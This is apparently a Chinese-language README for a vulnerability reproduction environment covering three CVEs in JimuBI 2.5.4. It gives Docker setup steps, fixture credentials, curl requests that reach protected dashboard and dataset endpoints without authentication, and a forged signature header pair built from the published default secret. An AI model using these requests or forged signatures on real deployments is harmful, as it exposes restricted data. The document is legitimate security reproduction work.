# JimuBI 2.5.4 —— CVE-2026-163626 漏洞复现环境

本目录是 JimuBI 2.5.4 的复现交付物：种子 CVE-2026-163626（`/drag/page/queryById`、`/drag/view` 缺少授权校验），以及由 NVD/CVE.org 关键词扩展得到并复现的 CVE-2026-163627（`/drag/onlDragDatasetHead/queryAllById` 仅靠可伪造签名保护）与 CVE-2026-163625（`DragSignatureAspect` 签名校验绕过）：
`poc/`（PoC）、`evidence/`（PCAP + 校验和 + 抓包溯源）、`REPORT-CVE-2026-163626.md`（逐条结论与边界）、`docs/`（扩展检索）、`MANIFEST.json`（交付契约）。

## 镜像与 tar

- 镜像 tag：`jimubi:2.5.4`，digest：`sha256:5d5768b92a7d7e0f66f687082e2323c989de687e3edd1daea116297cd39ad4dd`（单容器，role=repro）
- 外部 tar：放在交付目录之外的外部 tar 目录（本机 `/home/wsl/chat/docker_tar`），按 `*.tar` 自发现（文件名含 `jimubi` 与版本），**不放在交付目录内**；其 `sha256` / 字节数见 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes`（不依赖 `.tar.sha256` 伴生文件）
- 导入与启动：

```bash
docker load -i /path/to/<jimubi-2.5.4>.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':2.5.4$' | head -1)
docker run -dP --name jimubi_repro "$IMG"
PORT=$(docker port jimubi_repro 8085/tcp | head -1 | sed 's/.*://')
curl -s --noproxy '*' "http://127.0.0.1:$PORT/drag/page/queryById?id=1900000000000001001"
```

- `-P` 会把容器端口 8085/tcp 随机映射到宿主端口，**每次重建容器端口都不同**，必须 `docker port` 现查。
- 启动到可用约 10 秒（容器内先起 MariaDB 再起 Spring Boot），日志出现 `Started JimuReportApplication` 和 `JimuReport 积木报表平台 is running!` 即可访问。

## 镜像瘦身审计（slimming）

- profile：`repro-rebuild`；`before_bytes`=1119690779（未做 apt 清理/带推荐包的对照构建）；`after_bytes`=1065603202（最终镜像）
- methods：`apt-no-install-recommends`、`apt-lists-and-cache-cleanup-same-layer`、`dockerignore-excludes-m2-sources-and-logs`
- `verified_digest` 与镜像 digest 相同；最终镜像由 `repro-verify.sh` 重新验证（见 `MANIFEST.json`）。

## 默认凭据（实验夹具假凭据）

- 应用登录（Sa-Token）：账号 `admin`，口令 `JimubiLab2026`，可用环境变量 `JIMU_ADMIN_PASSWORD` 覆盖
- 容器内数据库（MariaDB 11.8）：`jimu` / `jimu`，库 `jimureport`，127.0.0.1:3306（仅容器内监听，未对外发布 3306）
- 以上均为复现夹具口令，不是真实环境凭据。

## 一键验证

1. 对照（受登录保护端点，应被拒）：
   `curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' "http://127.0.0.1:$PORT/drag/page/list?current=1&size=10"` → `302`（跳 `/login/login.html`）
   `curl -s --noproxy '*' -H 'X-Requested-With: XMLHttpRequest' "http://127.0.0.1:$PORT/drag/page/list?current=1&size=10"` → `{"code":500,"success":false,"message":"Token校验失败，无权限访问！"}`
2. 触发（无凭据）：`curl -s --noproxy '*' "http://127.0.0.1:$PORT/drag/page/queryById?id=1900000000000001001"` → HTTP 200，`success:true`，`protectionCode":"P9F3K2Q8"`，`template` 内含组件配置、数据集绑定 `finance_restricted_ds` 与外部 API URL
3. 触发（无凭据，XHR）：`curl -s --noproxy '*' -H 'X-Requested-With: XMLHttpRequest' "http://127.0.0.1:$PORT/drag/view?pageId=1900000000000001001"` → HTTP 200 返回看板视图 HTML（含 pageId）
4. 严格验证：`bash repro-verify.sh poc/cve-2026-163626.py --target "http://127.0.0.1:$PORT" --cve CVE-2026-163626 --capture-port "$PORT" --update-manifest --force`

数据库里预置了一条受限看板夹具：`onl_drag_page.id=1900000000000001001`（`protection_code=P9F3K2Q8`，组件绑定 API 数据集 `finance_restricted_ds`，外部 API URL 为占位域名 `api.example.invalid`）。官方示例库自带的样例看板 `protection_code` 为空或 NULL。

## 已知现象（不是坏了）

- 容器内没有 Redis：启动日志出现缓存/大屏推送相关提示，示例配置里 `spring.data.redis.listener.auto-startup: false`，不影响本漏洞路径。
- 未配置 AI api-key：日志有 `[JimuAI] ... AI 功能不可用` 警告，属正常。
- FreeMarker 启动警告 `Cannot find template location: [classpath:/templates]`：示例原有现象，不影响本接口。
- `/drag/view` 不带 `X-Requested-With: XMLHttpRequest` 时，示例的 `verifyToken` 会写 302 跳登录页（方法内部丢弃了 `verifyToken` 返回值继续渲染，但响应已是 302）；带 XHR 头即可看到 200 的看板视图 HTML。这是官方示例 `JmReportTokenServiceI` 实现的行为，报告里已写明。
- 页面模板里带官方示例自带的百度统计脚本（`hm.baidu.com`），容器无外网时加载失败，不影响功能。
- 端口、启动耗时、数据库初始化都在容器内完成；不要用 `--network host`。

## 安全声明

- 本例使用弱默认口令与夹具口令（`admin` / `JimubiLab2026`，数据库 `jimu/jimu`）；**仅用于漏洞复现/研究**，严禁把容器暴露到公网或不可信网络。
- `docker run -P/-p` 会发布到宿主所有接口（`0.0.0.0`）；需要限制时用 `-p 127.0.0.1::8085`。

## 这个环境不展示什么（边界）

- **没有 2.5.6 修复版本对照镜像**：2.5.6 的差异仅以静态字节码对比写在报告 §6.2，未动态验证。
- **不是 JeecgBoot 平台宿主**：用的是官方 `jimureport-example` v2.5.4 独立示例（Sa-Token 鉴权实现），平台宿主的 `JmReportTokenServiceI`/Shiro 实现可能改变 `/drag/view` 的 302 行为；`/drag/page/queryById` 被 `@JimuNoLoginRequired` 跳过拦截器是组件代码级行为。
- 夹具看板的 `protection_code` 是人工预置（官方样例数据未设置保护码）；保护码的客户端校验在前端 JS 里做本地比较，本报告只验证服务端把保护码与看板定义直接返回给未认证请求。
- 只验证了 2.5.4 一个版本（Maven Central 无 2.5.5 产物；同一受影响区间的 2.5.0/2.5.2/2.5.4.1 未逐一验证）。
- 外部 API 为占位域名 `api.example.invalid`，未验证真实 API 数据集取数。

## 复现结果

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-163626 | PASS | 72 | evidence/CVE-2026-163626.pcap | poc/cve-2026-163626.py | REPORT-CVE-2026-163626.md | unauth GET /drag/page/queryById?id=1900000000000001001 -> HTTP 200 success=true protectionCode=P9F3K2Q8, template exposes component config, dataset binding finance_restricted_ds and apiUrl https://api.example.invalid/bi/finance-restricted; unauth /drag/view?pageId returned view HTML (HTTP 200); control /drag/page/list denied |
| CVE-2026-163627 | PASS | 85 | evidence/CVE-2026-163627.pcap | poc/cve-2026-163627.py | REPORT-CVE-2026-163627.md | unauth GET /drag/onlDragDatasetHead/queryAllById?id=1900000000000001201 with forged X-Sign/V-Sign (default secret) returned HTTP 200 with querySql https://api.example.invalid/bi/finance-restricted and code finance_restricted_ds; dataset id obtained from unauth /drag/page/queryById; no-header/wrong-V-SIGN/login-protected controls denied |
| CVE-2026-163625 | PASS | 56 | evidence/CVE-2026-163625.pcap | poc/cve-2026-163625.py | REPORT-CVE-2026-163625.md | forged X-Sign=cve-2026-163625-const + constant V-Sign=5D0AC3F75C4B8CD807D771839C6479BE (md5 of sign payload + published example signatureSecret) bypassed @SignatureValidation: GET getDictByCodes?codes=sex -> HTTP 200 returned dict items, GET queryAllById?id=1900000000000001201 -> HTTP 200 returned dataset querySql; no-header/wrong-V-SIGN/expired-timestamp controls rejected |

总计 3 条：PASS=3 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
